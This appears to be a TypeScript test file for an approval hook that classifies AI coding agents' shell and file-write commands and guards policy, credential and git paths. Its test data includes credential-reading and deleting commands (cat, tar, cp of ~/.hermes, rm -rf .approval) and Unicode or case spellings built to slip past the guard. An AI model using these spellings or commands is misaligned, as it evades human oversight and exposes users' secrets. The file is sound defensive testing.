    eachNameReading(() => `${takeAmongEqual(["x", "y"])}${inEachEqualTurn(() => takeAmongEqual(claims)).join("")}`),
    ["xabc", "yabc"],
  );
  // A divergence inside reaches the caller: it is read as spelled too.
  assert.deepEqual(eachNameReading(() => inEachEqualTurn(() => foldNameExact("K")).join("")), ["k", "K"]);
});

test("equal claims: the folded reading takes each in turn, the as-spelled one the first, and a throw restores the turn", () => {
  const claims = ["a", "b", "c"];
  assert.equal(takeAmongEqual(claims), "a", "outside a reading, the first");
  assert.deepEqual(eachNameReading(() => takeAmongEqual(claims)), ["a", "b", "c"]);
  assert.deepEqual(eachNameReading(() => `${takeAmongEqual(claims)}${takeAmongEqual(["x", "y"])}`), ["ax", "by", "cx"]);
  assert.equal(withNamesAsSpelled(() => takeAmongEqual(claims)), "a");
  assert.deepEqual(withNamesAsSpelled(() => eachNameReading(() => takeAmongEqual(claims))), ["a"]);
  // With a diverging name the as-spelled answer comes last.
  assert.deepEqual(eachNameReading(() => `${takeAmongEqual(claims)}${foldNameExact("K")}`), ["ak", "bk", "ck", "aK"]);
  assert.throws(() =>
    eachNameReading(() => {
      if (takeAmongEqual(claims) === "b") throw new Error("second turn");
      return 0;
    }),
  );
  assert.equal(takeAmongEqual(claims), "a", "the turn is restored after a throw");
  assert.throws(() => takeAmongEqual([]), TypeError);
  // A nested reading takes every claim itself and leaves the outer turn alone.
  assert.deepEqual(
    eachNameReading(() => eachNameReading(() => takeAmongEqual(claims)).join("")),
    ["abc", "abc", "abc"],
  );
  // Inside an outer turn the as-spelled reading still takes the first claim.
  assert.deepEqual(
    eachNameReading(() => eachNameReading(() => `${takeAmongEqual(claims)}${foldNameExact("K")}`).join("")),
    ["akbkckaK", "akbkckaK", "akbkckaK", "aK"],
  );
});

test("routed entries that collide by case, through the hook", { skip }, () => {
  for (const extra of [OPEN_FIRST, CLOSED_FIRST]) {
    assert.ok(hook("echo x > spec/x", extra).includes("policy.edit.closed redirect-protected"));
    assert.ok(hook("echo x > SPEC/x", extra).includes("policy.edit.open redirect-protected"));
  }
});

const CONTROLS: readonly string[] = [
  "echo x > approval-notes.md",
  "echo x > docs/claude.txt",
  "echo x > src/approval/x.ts",
  "echo x > notes/my-APPROVAL.md.bak",
  "echo x > CLAUDE.md.orig",
  "echo x > .claudette/settings.json",
  "echo x > .cursors/hooks.json",
  "echo x > .github/workflow/ci.yml",
  "echo x > ａpproval.md",
  "echo x > .gİt/config",
];

test("controls that only contain a guarded name do not move", () => {
  for (const command of CONTROLS) {
    assert.deepEqual(pure(command), ["files.write.workspace redirect-write"], command);
  }
});

test("controls that only contain a guarded name do not move, through the hook", { skip }, () => {
  for (const command of CONTROLS) {
    assert.deepEqual(hook(command), ["files.write.workspace redirect-write"], command);
  }
});

test("grants stay exact: the skill-script shape and the install's .env.example", () => {
  // A grant makes a line lighter, so it keeps its exact spelling: a home
  // spelled in another case is the home to every guard, and never the
  // skill-script shape.
  assert.equal(isSkillScriptPath("/h/.hermes/skills/s/scripts/f.py"), true);
  assert.equal(isSkillScriptPath("/h/.HERMES/skills/s/scripts/f.py"), false);
  assert.equal(isSkillScriptPath(`/h/.herme${LONG_S}/skills/s/scripts/f.py`), false);
  // `.env.example` is exempt exactly; any other spelling stays a credential.
  assert.equal(isCredentialPath("~/.hermes/hermes-agent/.env.example"), false);
  assert.equal(isCredentialPath("~/.hermes/hermes-agent/.env.EXAMPLE"), true);
});

test("the hook's own passes fold: a home or key folder spelled with the long s", { skip }, (t) => {
  // The hook also reads the disk: a recursive read's root, a glob's
  // directory, a `cd` target. Made-up files stand in a fixture home and
  // checkout; each line is classified, never run. Each spelling takes the
  // canonical line's answer, and that answer names the credential found.
  const RESOLVED = "account.credential credential-path-resolved";
  mkdirSync(join(HOME, ".hermes", "profiles", "p"), { recursive: true });
  writeFileSync(join(HOME, ".hermes", ".env"), "MADE_UP=1\n");
  writeFileSync(join(HOME, ".hermes", "profiles", "p", ".env"), "MADE_UP=1\n");
  mkdirSync(join(HOME, ".hermes", "sub"));
  writeFileSync(join(HOME, ".hermes", "sub", ".env"), "MADE_UP=1\n");
  const dir = repo();
  mkdirSync(join(dir, ".approval", "keys"), { recursive: true });
  writeFileSync(join(dir, ".approval", "keys", "k1"), "made-up\n");
  // A home in the checkout with no credential right under it: only the
  // root's own kind can call a recursive read of it a credential read.
  mkdirSync(join(dir, ".hermes", "profiles", "q"), { recursive: true });
  writeFileSync(join(dir, ".hermes", "profiles", "q", ".env"), "MADE_UP=1\n");
  // Decided by the text alone, on every volume: the approval home's file
  // names, the Hermes home and a credential file's name under a directory
  // the line does not resolve. Each depends on one compare of the hook
  // (found by planting `toLowerCase()` back in each, one at a time).
  const byText: readonly (readonly [string, string])[] = [
    ["cat $H/keys", `cat $H/key${LONG_S}`],
    ["cat $X/.hermes/$F", `cat $X/.herme${LONG_S}/$F`],
    ["cat $X/y/auth.json", `cat $X/y/auth.j${LONG_S}on`],
  ];
  // Decided on the disk, so only where the volume opens `.herme<U+017F>` as
  // `.hermes` (APFS does; a case-sensitive volume keeps them apart, and there
  // the spelled folder is another folder, which does not exist). The last two
  // each depend on one compare: the read root's kind, and the folder that
  // holds a credential.
  const onDisk: readonly (readonly [string, string])[] = [
    ["grep -r x ~/.hermes", `grep -r x ~/.herme${LONG_S}`],
    ["cat ~/.hermes/*", `cat ~/.herme${LONG_S}/*`],
    ["cd ~/.hermes && cat .env", `cd ~/.herme${LONG_S} && cat .env`],
    ["tar cf - ~/.hermes", `tar cf - ~/.herme${LONG_S}`],
    ["cp -r ~/.hermes /tmp/x", `cp -r ~/.herme${LONG_S} /tmp/x`],
    ["cd .approval/keys && cat k1", `cd .approval/key${LONG_S} && cat k1`],
    ["grep -r x .hermes", `grep -r x .herme${LONG_S}`],
    ["grep -r x ~/.hermes/sub", `grep -r x ~/.herme${LONG_S}/sub`],
  ];
  const volumeFolds = existsSync(join(HOME, `.herme${LONG_S}`));
  if (!volumeFolds) t.diagnostic("this volume does not fold names: the on-disk pairs are not asserted here");
  try {
    for (const [canonical, spelled] of volumeFolds ? [...byText, ...onDisk] : byText) {
      const want = hook(canonical);
      // Build-6 round two (L62542): the pure classifier now reads
      // `$X/.hermes/$F` as a possible credential file itself, before the
      // hook's pass resolves it; the class is the same.
      const pureDecides = canonical === "cat $X/.hermes/$F";
      assert.ok(pureDecides ? want.includes("account.credential credential-path") : want.includes(RESOLVED), `${canonical}: ${want.join(" ; ")}`);
      // The canonical line's answer, then what main gave the spelling.
      const got = hook(spelled);
      for (const entry of want) assert.ok(got.includes(entry), `${spelled}: ${entry} in ${got.join(" ; ")}`);
      for (const entry of spelledHook(spelled)) assert.ok(got.some((have) => have.split(" ")[0] === entry.split(" ")[0]), `${spelled}: main's ${entry}`);
    }
  } finally {
    rmSync(join(HOME, ".hermes"), { recursive: true, force: true });
    rmSync(join(dir, ".approval"), { recursive: true, force: true });
    rmSync(join(dir, ".hermes"), { recursive: true, force: true });
  }
});

test("git ref names fold as file names: trunk and tag spellings, beside main's class", () => {
  for (const [spelled, canonical] of [
    [`git push origin ma${LONG_S}ter`, "git push origin master"],
    [`git push origin ma${LIGATURE_ST}er`, "git push origin master"],
    [`git push origin lane:refs/head${LONG_S}/main`, "git push origin lane:refs/heads/main"],
    [`git push origin tag${LONG_S}/v1`, "git push origin tags/v1"],
  ] as const) {
    assert.deepEqual(pure(spelled), union(pure(canonical), spelledPure(spelled)), spelled);
    assert.notDeepEqual(pure(spelled), spelledPure(spelled), spelled);
  }
  assert.notDeepEqual(pure("git push origin master"), pure("git push origin lane"));
});

test("the as-spelled reading answers what main 21fc5fdc answers, at each kind of compare", () => {
  // Pinned from main 21fc5fdc's own classifier. A compare that was EXACT on
  // main stays exact as spelled (`.APPROVAL`, `Approval.MD`, `claude.md`, a
  // policy entry); one that LOWERED stays lowered (the Hermes home, the
  // credential rows, `.git`, the trunk and tag names).
  const MAIN: readonly (readonly [string, readonly ProtectedPathEntry[], readonly string[]])[] = [
    ["echo x > .APPROVAL/env", [], ["files.write.workspace redirect-write"]],
    ["echo x > Approval.MD", [], ["files.write.workspace redirect-write"]],
    [">> Approval.md", [], ["files.write.workspace redirect-write"]],
    ["echo x > .approval/LOG/x", [], [WRITE_CORE]],
    ["echo x > claude.md", [], ["files.write.workspace redirect-write"]],
    ["echo x > .Claude/settings.json", [], ["files.write.workspace redirect-write"]],
    [`echo x > .cursor/hoo${KELVIN}s.json`, [], ["files.write.workspace redirect-write"]],
    ["echo x > Design/x", ["design/"], ["files.write.workspace redirect-write"]],
    ["echo x > design/x", ["DESIGN/"], ["files.write.workspace redirect-write"]],
    ["echo x > ~/.HERMES/config.yaml", [], [WRITE_CORE]],
    [`echo x > ~/.herme${LONG_S}/config.yaml`, [], ["files.write.workspace redirect-write"]],
    ["cat .APPROVAL/ENV", [], [CREDENTIAL]],
    [`cp x .approval/key${LONG_S}/k1`, [], ["policy.core protected-path"]],
    ["echo x > .GIT/config", [], ["vcs.history.rewrite git-dir-write"]],
    [`echo x > .g${DOTLESS_I}t/config`, [], ["files.write.workspace redirect-write"]],
    ["echo x > ~/.GITCONFIG", [], ["vcs.history.rewrite git-config-file-write"]],
    ["git push origin MAIN", [], ["vcs.push.main git-push-main"]],
    ["git push origin TAGS/v1", [], ["release.publish git-push-tag"]],
    [`git push origin ma${LONG_S}ter`, [], ["vcs.push.branch git-push-branch"]],
  ];
  for (const [line, extra, main] of MAIN) {
    assert.deepEqual(spelledPure(line, extra), main, line);
    // And the line's answer contains it.
    const got = pure(line, extra);
    for (const entry of main) assert.ok(got.includes(entry), `${line}: ${entry} in ${got.join(" ; ")}`);
  }
});

test("the as-spelled reading is never left on: a throw, a nested reading and a promise all restore it", () => {
  assert.equal(namesReadAsSpelled(), false);
  assert.throws(
    () =>
      withNamesAsSpelled(() => {
        assert.equal(namesReadAsSpelled(), true);
        throw new Error("thrown inside");
      }),
    /thrown inside/u,
  );
  assert.equal(namesReadAsSpelled(), false);
  // The as-spelled run of a two-reading call throws: still folded after.
  assert.throws(
    () =>
      eachNameReading(() => {
        foldNameExact("APPROVAL.md");
        if (namesReadAsSpelled()) throw new Error("second reading");
        return 1;
      }),
    /second reading/u,
  );
  assert.equal(namesReadAsSpelled(), false);
  withNamesAsSpelled(() => {
    withNamesAsSpelled(() => undefined);
    assert.equal(namesReadAsSpelled(), true, "an inner reading restores the outer one");
  });
  assert.equal(namesReadAsSpelled(), false);
  assert.throws(() => withNamesAsSpelled(() => Promise.resolve(1)), /synchronously/u);
  assert.equal(namesReadAsSpelled(), false);
  // And the classifier still folds afterwards.
  assert.equal(pure("echo x > Approval.MD")[0], WRITE_CORE);
});

test("the second reading runs only where the two readings can differ", () => {
  assert.equal(eachNameReading(() => classifyCommand("echo x > notes.txt")).length, 1);
  assert.equal(eachNameReading(() => classifyCommand("echo x > .approval/log/x")).length, 1);
  assert.equal(eachNameReading(() => classifyCommand("echo x > Approval.MD")).length, 2);
  assert.equal(eachNameReading(() => classifyCommand("echo x > approval.md")).length, 2);
  assert.equal(eachNameReading(() => classifyCommand(`echo x > .claude/${LONG_S}ettings.json`)).length, 2);
  // Two equal claims (both routes), then the as-spelled reading.
  assert.equal(eachNameReading(() => classifyCommand("echo x > spec/x", OPEN_FIRST)).length, 3);
});

// ---------------------------------------------------------------------------
// Codex's two cases through the REAL hook: `approval hook claude-code` with an
// attested policy in a fixture checkout, for the Bash tool and the Write tool.
// ---------------------------------------------------------------------------

/** dist/tests/guarded-names-fold-case.test.js -> dist/src/cli/main.js */
const CLI_ENTRY = fileURLToPath(new URL("../src/cli/main.js", import.meta.url));

function runCli(args: readonly string[], cwd: string, input = ""): { code: number; stdout: string; stderr: string } {
  const env = { ...process.env };
  delete env["APPROVAL_HUMAN"];
  const ran = spawnSync(process.execPath, [CLI_ENTRY, ...args], { cwd, encoding: "utf8", env, input });
  assert.equal(ran.error, undefined, String(ran.error));
  return { code: ran.status ?? -1, stdout: ran.stdout, stderr: ran.stderr };
}

const POLICY_HEAD = ["# Policy", "", "```yaml approval-policy", 'version: "0.1"', "defaults:", "  autonomy: manual", '  approval_ttl: "1h"', "  on_expiry: reject"];
const POLICY_TAIL = ["  read.*:", "    autonomy: autonomous", "  files.write.workspace:", "    autonomy: autonomous"];

/** Policy A: `policy.core` human-only, `log.mutate` autonomous. */
const POLICY_A = [...POLICY_HEAD, "classes:", ...POLICY_TAIL, "  policy.core:", "    autonomy: human-only", "  log.mutate:", "    autonomy: autonomous", "```", ""].join("\n");

/** Policy B: the two routed entries in one order, `open` autonomous and `closed` manual. */
function policyB(entries: readonly ProtectedPathEntry[]): string {
  const routed = entries.flatMap((entry) => (typeof entry === "string" ? [`  - ${entry}`] : [`  - path: ${entry.path}`, `    class: ${entry.class}`]));
  return [...POLICY_HEAD, "protected_paths:", ...routed, "classes:", ...POLICY_TAIL, "  policy.edit.open:", "    autonomy: autonomous", "  policy.edit.closed:", "    autonomy: manual", "```", ""].join("\n");
}

let labs = 0;
function attestedLab(policy: string): string {
  labs += 1;
  const dir = join(scratch, `lab-${labs}`);
  mkdirSync(dir, { recursive: true });
  writeFileSync(join(dir, "APPROVAL.md"), policy);
  const attested = runCli(["policy", "attest", "--as", "human:alice"], dir);
  assert.equal(attested.code, 0, attested.stderr);
  return dir;
}

/** The decision the real hook gives one tool call, and its reason. */
function decide(dir: string, tool: Record<string, unknown>): { permission: string; reason: string } {
  labs += 1;
  const ran = runCli(
    ["hook", "claude-code", "--as", "agent:cc", "--timeout", "1s", "--interval", "100ms"],
    dir,
    JSON.stringify({ hook_event_name: "PreToolUse", session_id: "fold", tool_use_id: `fold-${labs}`, cwd: dir, transcript_path: "/dev/null", ...tool }),
  );
  assert.equal(ran.code, 0, ran.stderr);
  const output = (JSON.parse(ran.stdout) as { hookSpecificOutput: { permissionDecision: string; permissionDecisionReason: string } }).hookSpecificOutput;
  return { permission: output.permissionDecision, reason: output.permissionDecisionReason };
}

const bash = (command: string): Record<string, unknown> => ({ tool_name: "Bash", tool_input: { command } });
const write = (file: string): Record<string, unknown> => ({ tool_name: "Write", tool_input: { file_path: file, content: "x\n" } });

/** How strict a decision is: allow, then a manual wait that timed out, then a human-only refusal. */
function strictness(decision: { permission: string; reason: string }): number {
  if (decision.permission === "allow") return 0;
  if (decision.reason.startsWith("hook-timeout: ")) return 1;
  return 2;
}

test("codex's case 1 through the real hook: policy.core human-only, log.mutate autonomous; .approval/LOG/x is refused as main refuses it", { skip }, () => {
  const dir = attestedLab(POLICY_A);
  // Main 21fc5fdc: `hook-class-human-only: class policy.core ...` for both tools.
  for (const tool of [bash("echo x > .approval/LOG/x"), write(".approval/LOG/x")]) {
    const decision = decide(dir, tool);
    assert.equal(decision.permission, "deny", decision.reason);
    assert.match(decision.reason, /^hook-class-human-only: class policy\.core /u);
  }
  // The canonical log path keeps the policy's own answer for it.
  assert.equal(decide(dir, bash("echo x > .approval/log/x")).permission, "allow");
});

test("codex's case 2 through the real hook: colliding routed entries are never lighter than main, in both orders", { skip }, () => {
  // Main 21fc5fdc, in either order: `spec/x` waits (closed, manual) and
  // `SPEC/x` is allowed (open, autonomous).
  const MAIN: Readonly<Record<string, number>> = { "spec/x": 1, "SPEC/x": 0 };
  for (const entries of [OPEN_FIRST, CLOSED_FIRST]) {
    const dir = attestedLab(policyB(entries));
    for (const target of ["spec/x", "SPEC/x"]) {
      for (const tool of [bash(`echo x > ${target}`), write(target)]) {
        const decision = decide(dir, tool);
        assert.ok(
          strictness(decision) >= (MAIN[target] ?? 2),
          `${JSON.stringify(entries)} ${JSON.stringify(tool)}: ${decision.permission} ${decision.reason}`,
        );
        if (target === "spec/x") assert.match(decision.reason, /policy\.edit\.closed/u);
      }
    }
  }
});

test("a Codex apply_patch target keeps every class either reading gives it", () => {
  const root = join(scratch, "patch");
  mkdirSync(root, { recursive: true });
  const parsed = parseApplyPatch(["*** Begin Patch", "*** Add File: .approval/LOG/x", "+x", "*** End Patch"].join("\n"));
  assert.equal(parsed.ok, true);
  if (!parsed.ok) return;
  const classified = classifyApplyPatch(parsed, root);
  assert.equal(classified.ok, true, classified.ok ? "" : classified.detail);
  if (!classified.ok) return;
  assert.deepEqual(classified.classes, ["log.mutate", "policy.core"]);
});

// ---------------------------------------------------------------------------
// The Hermes-home walk is linear (the lead's S2 on #688), and answers as the
// per-segment walk did.
// ---------------------------------------------------------------------------

/** The per-segment walk the linear one replaced (main 21fc5fdc's `hermesTailClass` and `maybeHomeTails`), as the oracle. */
function oldTailClass(tail: readonly string[], judge: (tail: readonly string[]) => string | null): string | null {
  const answers = [judge(tail)];
  const resolved: string[] = [];
  let escaped = false;
  for (const part of tail) {
    if (part === "..") {
      if (resolved.length === 0) {
        escaped = true;
        break;
      }
      resolved.pop();
    } else {
      resolved.push(part);
    }
  }
  if (!escaped && tail.includes("..")) answers.push(judge(resolved));
  for (const strictest of ["policy.core", "cron.manage", "credential"]) if (answers.includes(strictest)) return strictest;
  return null;
}

function oldMaybeTails(tail: readonly string[]): (readonly string[])[] {
  const tails: (readonly string[])[] = [tail];
  for (const [at, part] of tail.entries()) if (part === "..") tails.push(tail.slice(at + 1));
  return tails;
}

/** The two judges, as the classifier has them in the folded reading (they read four segments at most). */
function profileTail(tail: readonly string[]): readonly string[] {
  const first = tail[0];
  return first !== undefined && foldFileName(first) === "profiles" && tail[1] !== undefined ? tail.slice(2) : tail;
}
function organJudge(full: readonly string[]): string | null {
  const tail = profileTail(full);
  const next = tail[0] === undefined ? undefined : foldFileName(tail[0]);
  if (
    next === undefined || next === "config.yaml" || next === "config.yml" || next === "agent-hooks" || next === "approval" ||
    next === ".env" || next.startsWith(".env.") || next === "auth.json" || next.startsWith("shell-hooks-allowlist.json") ||
    next.startsWith("hooks") || next === "hermes-agent" || next === "plugins" || next === ".op.env" || next.startsWith(".op.env.")
  ) return "policy.core";
  return next === "scripts" ? "cron.manage" : null;
}
function credentialJudge(full: readonly string[]): string | null {
  const tail = profileTail(full);
  const next = tail[0] === undefined ? undefined : foldFileName(tail[0]);
  if (next === undefined) return null;
  if (next === ".env" || next.startsWith(".env.") || next === "auth.json" || next === ".op.env" || next.startsWith(".op.env.")) return "credential";
  if (next !== "hermes-agent") return null;
  const file = tail[1] === undefined ? undefined : foldFileName(tail[1]);
  return file !== undefined && (file === ".env" || (file.startsWith(".env.") && tail[1] !== ".env.example")) ? "credential" : null;
}

test("the linear Hermes walk answers every tail as the per-segment walk did (seeded fuzz)", () => {
  let seed = 688;
  const next = (): number => {
    seed = (Math.imul(seed, 1664525) + 1013904223) >>> 0;
    return seed / 4294967296;
  };
  const NAMES = [
    ".hermes", "$HERMES_HOME", "$X", "..", "..", "..", "profiles", "p", "config.yaml", "agent-hooks", "approval", ".env",
    ".env.example", "auth.json", ".op.env", "shell-hooks-allowlist.json.lock", "hooks", "hermes-agent", "plugins", "scripts", "x", "workspace",
  ];
  let checked = 0;
  for (let round = 0; round < 3000; round += 1) {
    const segments = Array.from({ length: 1 + Math.floor(next() * 12) }, () => NAMES[Math.floor(next() * NAMES.length)] as string);
    const tails = hermesTails(segments);
    for (let start = 0; start <= segments.length; start += 1) {
      const tail = segments.slice(start);
      const want = [
        tail.includes(".."),
        oldTailClass(tail, organJudge),
        oldMaybeTails(tail).some((each) => each.length > 0 && oldTailClass(each, organJudge) === "policy.core"),
        oldTailClass(tail, credentialJudge) !== null,
        oldMaybeTails(tail).some((each) => oldTailClass(each, credentialJudge) !== null),
      ];
      const got = [tails.dotdotFrom(start), tails.organClass(start), tails.maybeOrgan(start), tails.credential(start), tails.maybeCredential(start)];
      assert.deepEqual(got, want, `${segments.join("/")} from ${start}`);
      checked += 1;
    }
  }
  assert.ok(checked > 10_000);
});

test("a long path of Hermes homes costs about what a same-length ordinary path costs", () => {
  // A ratio, not a fixed bound: CI's runner is several times slower than a
  // laptop. The per-segment walk cost the square of the length here (seconds
  // at this size); the linear one is a few times the control at most.
  const SIZE = 256 * 1024;
  const fill = (unit: string): string => unit.repeat(Math.ceil(SIZE / unit.length)).slice(0, SIZE);
  const cpu = (run: () => void): number => {
    const start = process.cpuUsage();
    run();
    const used = process.cpuUsage(start);
    return (used.user + used.system) / 1e6;
  };
  const judge = (word: string): void => {
    protectedPathClasses(word);
    isCredentialPath(word);
    classifyCommand(`echo x > ${word}`);
  };
  const control = cpu(() => judge(`${fill(".hermez/x/")}.env`));
  // `$X/../` is the shape that took one tail slice per `..` before the walk
  // was linear: the square of the length in memory as well as time.
  for (const unit of [".hermes/x/", ".HERMES/x/", `.herme${LONG_S}/x/`, "$X/x/", "$X/../"]) {
    for (const end of [".env", "../.env"]) {
      const word = `${fill(unit)}${end}`;
      const spent = cpu(() => judge(word));
      // Measuring only (#720's list): a relative cell with a constant of 1 CPU s.
      console.log(`# cost-line: FOLD hermes homes ${unit}…${end}: ${spent.toFixed(3)} CPU s (control ${control.toFixed(3)}; relative bound ${(8 * control + 1).toFixed(3)}; node ${process.version})`);
      assert.ok(spent <= 8 * control + 1, `${unit}…${end}: ${spent.toFixed(3)} s against a control of ${control.toFixed(3)} s`);
    }
  }
});

// ---------------------------------------------------------------------------
// HFS+ ignores some code points inside a name (the lead's S1 on #688),
// measured on an HFS+ image: U+200C..U+200F, U+202A..U+202E, U+206A..U+206F
// and U+FEFF, and no other code point from U+0080 up.
// ---------------------------------------------------------------------------

test("foldFileName drops the code points HFS+ ignores, each range whole, and nothing beside them", () => {
  const RANGES: readonly (readonly [number, number])[] = [
    [0x200c, 0x200f],
    [0x202a, 0x202e],
    [0x206a, 0x206f],
    [0xfeff, 0xfeff],
  ];
  for (const [from, to] of RANGES) {
    for (let cp = from; cp <= to; cp += 1) {
      const ch = String.fromCodePoint(cp);
      assert.equal(foldFileName(`APPRO${ch}VAL.md`), "approval.md", `U+${cp.toString(16)}`);
      assert.equal(foldFileName(`${ch}.approval${ch}`), ".approval", `U+${cp.toString(16)} at the ends`);
    }
    // The neighbours stay: HFS+ opens them as other names.
    for (const cp of [from - 1, to + 1]) {
      assert.notEqual(foldFileName(`APPRO${String.fromCodePoint(cp)}VAL.md`), "approval.md", `U+${cp.toString(16)}`);
    }
  }
  // A name made only of them folds to the empty name, which no guarded name is.
  assert.equal(foldFileName("‍﻿"), "");
  assert.equal(protectedPathClass("‍"), null);
});

test("HFS+ spellings of a guarded name take the canonical class, beside main's class", () => {
  for (const [command, canonical] of [
    ["echo x > APPRO‍VAL.md", "echo x > APPROVAL.md"],
    ["echo x > APPROVAL.md﻿", "echo x > APPROVAL.md"],
    ["echo x > .appro‍val/env", "echo x > .approval/env"],
    ["rm -rf .appro‍val", "rm -rf .approval"],
  ] as const) {
    const want = pure(canonical);
    assert.equal(pure(command)[0], want[0], command);
    assert.deepEqual(pure(command), union(want, spelledPure(command)), command);
  }
  assert.deepEqual(pure("echo x > APPRO‍VAL.md"), [WRITE_CORE, "files.write.workspace redirect-write"]);
});

// ---------------------------------------------------------------------------
// The route floor reads a policy entry as spelled (the lead's S3 on #688): no
// policy that loads on main fails to load here.
// ---------------------------------------------------------------------------

function routedPolicy(path: string): string {
  return [...POLICY_HEAD, "protected_paths:", `  - path: ${path}`, "    class: policy.edit.mine", "classes:", ...POLICY_TAIL, "  policy.edit.mine:", "    autonomy: autonomous", "```", ""].join("\n");
}

test("a routed entry spelled like a built-in path in another case loads, and its route never lightens that path", () => {
  for (const path of [".APPROVAL/x", "Approval.md", ".Claude/settings.json"]) {
    labs += 1;
    const file = join(scratch, `routed-${labs}.md`);
    writeFileSync(file, routedPolicy(path));
    const loaded = loadPolicy({ file });
    assert.equal(loaded.ok, true, loaded.ok ? "" : `${loaded.code}: ${loaded.message}`);
    assert.equal(protectedRouteSpellingNotes(loaded).length, 1, path);
  }
  // The canonical spelling is refused, as on main.
  const file = join(scratch, "routed-canonical.md");
  writeFileSync(file, routedPolicy(".approval/x"));
  const refused = loadPolicy({ file });
  assert.equal(refused.ok, false);
  assert.equal(refused.ok ? "" : refused.code, "protected-route-floor");
  // A command aimed at the spelled path keeps main's class (the route, as
  // spelled) and takes the folded built-in class first.
  const extra: ProtectedPathEntry[] = [{ path: ".APPROVAL/x", class: "policy.edit.mine" }];
  assert.deepEqual(spelledPure("echo x > .APPROVAL/x", extra), ["policy.edit.mine redirect-protected"]);
  assert.deepEqual(pure("echo x > .APPROVAL/x", extra), [WRITE_CORE, "policy.edit.mine redirect-protected"]);
  assert.deepEqual(pure("echo x > .approval/x", extra), [WRITE_CORE]);
});

test("a route that names a built-in policy.edit path only in another case never re-labels it (review S1 on #688)", () => {
  // The load floor reads an entry as spelled, so it never judged this route;
  // main let `.GitHub/workflows/ci.yml` through as the routed class alone,
  // and APFS opens that as the workflow file.
  const EDIT = "policy.edit redirect-protected";
  const CI = "policy.edit.ci redirect-protected";
  const ci: ProtectedPathEntry[] = [{ path: ".GitHub/workflows/", class: "policy.edit.ci" }];
  assert.deepEqual(spelledPure("echo x > .GitHub/workflows/ci.yml", ci), [CI]);
  for (const target of [".GitHub/workflows/ci.yml", ".github/workflows/ci.yml", "sub/.GitHub/workflows/a/b.yml"]) {
    assert.deepEqual(pure(`echo x > ${target}`, ci), [EDIT, CI], target);
    assert.deepEqual(protectedPathClasses(target, ci), ["policy.edit", "policy.edit.ci"], target);
  }
  // A third spelling was an ordinary write on main, and keeps that class too.
  assert.deepEqual(pure("echo x > .GITHUB/Workflows/ci.yml", ci), [EDIT, CI, "files.write.workspace redirect-write"]);
  // A protected file name in another case, and a deeper entry under the folder.
  const prose: ProtectedPathEntry[] = [{ path: "Claude.md", class: "policy.edit.prose" }];
  for (const target of ["Claude.md", "CLAUDE.md", "docs/claude.md"]) {
    assert.deepEqual(protectedPathClasses(target, prose), ["policy.edit", "policy.edit.prose"], target);
  }
  const deep: ProtectedPathEntry[] = [{ path: ".GitHub/workflows/release/", class: "policy.edit.release" }];
  assert.deepEqual(protectedPathClasses(".github/workflows/release/x.yml", deep), ["policy.edit", "policy.edit.release"]);
  assert.deepEqual(protectedPathClasses(".github/workflows/ci.yml", deep), ["policy.edit"]);
  // The canonical spelling is the floor's to judge at load, so its route
  // answers alone, as on main.
  const canonical: ProtectedPathEntry[] = [{ path: ".github/workflows/", class: "policy.edit.ci" }];
  assert.deepEqual(protectedPathClasses(".github/workflows/ci.yml", canonical), ["policy.edit.ci"]);
  assert.deepEqual(protectedPathClasses(".GitHub/workflows/ci.yml", canonical), ["policy.edit.ci"]);
  // Tied with a judged route, the unjudged one still brings the built-in class.
  assert.deepEqual(protectedPathClasses(".github/workflows/ci.yml", [...canonical, { path: ".GitHub/workflows/", class: "policy.edit.other" }]), [
    "policy.edit",
    "policy.edit.ci",
    "policy.edit.other",
  ]);
  // A route on a path the runtime does not protect is not touched.
  const design: ProtectedPathEntry[] = [{ path: "Design/", class: "policy.edit.design" }];
  assert.deepEqual(protectedPathClasses("design/x.md", design), ["policy.edit.design"]);
});

/** `.GitHub/workflows/` routed to a class the policy runs unattended; `policy.edit` itself is manual (the default). */
const POLICY_CI = [...POLICY_HEAD, "protected_paths:", "  - path: .GitHub/workflows/", "    class: policy.edit.ci", "classes:", ...POLICY_TAIL, "  policy.edit.ci:", "    autonomy: autonomous", "```", ""].join("\n");

test("through the real hook, a workflow write still asks under a policy that routes .GitHub/workflows/ to an unattended class", { skip }, () => {
  // The policy loads, as on main (the floor reads the entry as spelled).
  const dir = attestedLab(POLICY_CI);
  for (const target of [".GitHub/workflows/ci.yml", ".github/workflows/ci.yml"]) {
    for (const tool of [bash(`echo x > ${target}`), write(target)]) {
      const decision = decide(dir, tool);
      assert.equal(strictness(decision), 1, `${JSON.stringify(tool)}: ${decision.permission} ${decision.reason}`);
      assert.match(decision.reason, /:policy\.edit within /u, decision.reason);
    }
  }
  const checked = runCli(["policy", "check", "files.write.workspace"], dir);
  assert.equal(checked.code, 0, checked.stderr);
  assert.match(
    checked.stdout,
    /note: protected_paths entry "\.GitHub\/workflows\/" names a built-in policy\.edit path in another spelling; the built-in class always applies to that path, and the route to "policy\.edit\.ci" is judged beside it and can only make the answer stricter\./u,
  );
});

test("through the real hook, two routes that differ only by case give the stricter decision for every spelling, in both orders", { skip }, () => {
  for (const entries of [OPEN_FIRST, CLOSED_FIRST]) {
    const dir = attestedLab(policyB(entries));
    for (const target of ["spec/x", "SPEC/x", "Spec/x"]) {
      for (const tool of [bash(`echo x > ${target}`), write(target)]) {
        const decision = decide(dir, tool);
        assert.equal(strictness(decision), 1, `${JSON.stringify(entries)} ${JSON.stringify(tool)}: ${decision.permission} ${decision.reason}`);
        assert.match(decision.reason, /policy\.edit\.closed/u);
      }
    }
  }
});

test("under such a policy the real hook answers an ordinary write as main does, and policy check names the entry", { skip }, () => {
  for (const path of [".APPROVAL/x", "Approval.md", ".Claude/settings.json"]) {
    const dir = attestedLab(routedPolicy(path));
    const decision = decide(dir, bash("echo x > a.txt"));
    assert.equal(decision.permission, "allow", `${path}: ${decision.reason}`);
    const checked = runCli(["policy", "check", "files.write.workspace"], dir);
    assert.equal(checked.code, 0, checked.stderr);
    assert.match(checked.stdout, new RegExp(`note: protected_paths entry "${path.replace(/[.]/gu, "\\.")}" names a built-in policy\\.core path in another spelling; the built-in class answers that path, and the route to "policy\\.edit\\.mine" never lightens it\\.`, "u"));
  }
});

// ---------------------------------------------------------------------------
// Every protected target of a segment is judged (review-b's FINDING on main,
// the lead's ruling: one command writing two routed paths was judged by the
// first named only).
// ---------------------------------------------------------------------------

/** The shape of this repository's own entries: design docs light, CI strict. */
const TWO_ROUTES: ProtectedPathEntry[] = [
  { path: "SPEC.md", class: "policy.edit.spec" },
  { path: "design/", class: "policy.edit.design" },
  { path: ".github/workflows/", class: "policy.edit.ci" },
];

